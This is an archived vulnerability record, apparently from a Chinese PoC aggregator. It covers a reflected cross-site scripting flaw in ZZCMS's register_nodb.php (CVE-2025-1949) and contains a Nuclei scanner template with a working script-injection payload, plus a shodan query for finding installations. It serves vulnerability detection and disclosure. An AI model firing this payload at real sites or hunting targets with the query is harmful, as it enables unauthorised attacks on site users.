---
title: 'zzcms-register-xss: Zzcms `register_nodb.php` - Cross Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: zzcms
product: Zzcms
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/zzcms-register-xss.yaml
biupoc_url: https://poc.biu.life/ti/eYHtwueJ_znTdIg179c7suIg1b4MnkmaDzCWKuAScGsNewTzf43HH_7IRiZqWyFjTHII_NxUSXLs8KpUAHUSy3qOYzfz6p-XskE_sscMMrz-qcE
references:
- https://pentest-tools.com/vulnerabilities-exploits/zzcms-register-nodbphp-cross-site-scripting_27082
- https://vuldb.com/submit/508909
- https://cvefeed.io/vuln/detail/CVE-2025-1949
- https://vuldb.com/vuln/298541
- https://nvd.nist.gov/vuln/detail/CVE-2025-1949
- https://github.com/Sinon2003/cve/blob/main/zzcms/xss-register_nodb.php.md
- https://github.com/advisories/GHSA-7w6g-vq95-c259
- https://www.tenable.com/cve/CVE-2025-1949
- https://cve.org/CVERecord?id=CVE-2025-1949
---

# zzcms-register-xss: Zzcms `register_nodb.php` - Cross Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/eYHtwueJ_znTdIg179c7suIg1b4MnkmaDzCWKuAScGsNewTzf43HH_7IRiZqWyFjTHII_NxUSXLs8KpUAHUSy3qOYzfz6p-XskE_sscMMrz-qcE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Zzcms
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Identified a reflected Cross-Site Scripting (XSS) vulnerability in register_nodb.php of ZZCMS, which allowed injection of malicious scripts via user-supplied input.

## PoC

```yaml
id: zzcms-register-xss

info:
  name: Zzcms `register_nodb.php` - Cross Site Scripting
  author: 3th1c_yuk1
  severity: medium
  description: |
    Identified a reflected Cross-Site Scripting (XSS) vulnerability in register_nodb.php of ZZCMS, which allowed injection of malicious scripts via user-supplied input.
  reference:
    - https://github.com/Sinon2003/cve/blob/main/zzcms/xss-register_nodb.php.md
  metadata:
    verified: true
    max-request: 1
    shodan-query: html:"zzcms"
  tags: xss,zzcms,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/3/ucenter_api/code/register_nodb.php/"><script>alert(document.domain)</script>'

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"><script>alert(document.domain)</script>'
          - 'example=register'
        condition: and

      - type: word
        part: content_type
        words:
          - "text/html"

      - type: status
        status:
          - 200
# digest: 4a0a00473045022036b2e2422c647cd1c629c6d38418d4a9a451299467da4d484d8729aa854b2282022100dd05e77f86a82d78bb36505e08ac1f751932a8072da2c0734bfb4055c1bc6c9b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_zzcms-register-xss-zzcms-register-nodb-php-cross-site-scripting.yaml`](../../pocs/2025/2025_zzcms-register-xss-zzcms-register-nodb-php-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/zzcms-register-xss.yaml
- https://pentest-tools.com/vulnerabilities-exploits/zzcms-register-nodbphp-cross-site-scripting_27082
- https://vuldb.com/submit/508909
- https://cvefeed.io/vuln/detail/CVE-2025-1949
- https://vuldb.com/vuln/298541
- https://nvd.nist.gov/vuln/detail/CVE-2025-1949
- https://github.com/Sinon2003/cve/blob/main/zzcms/xss-register_nodb.php.md
- https://github.com/advisories/GHSA-7w6g-vq95-c259
- https://www.tenable.com/cve/CVE-2025-1949
- https://cve.org/CVERecord?id=CVE-2025-1949
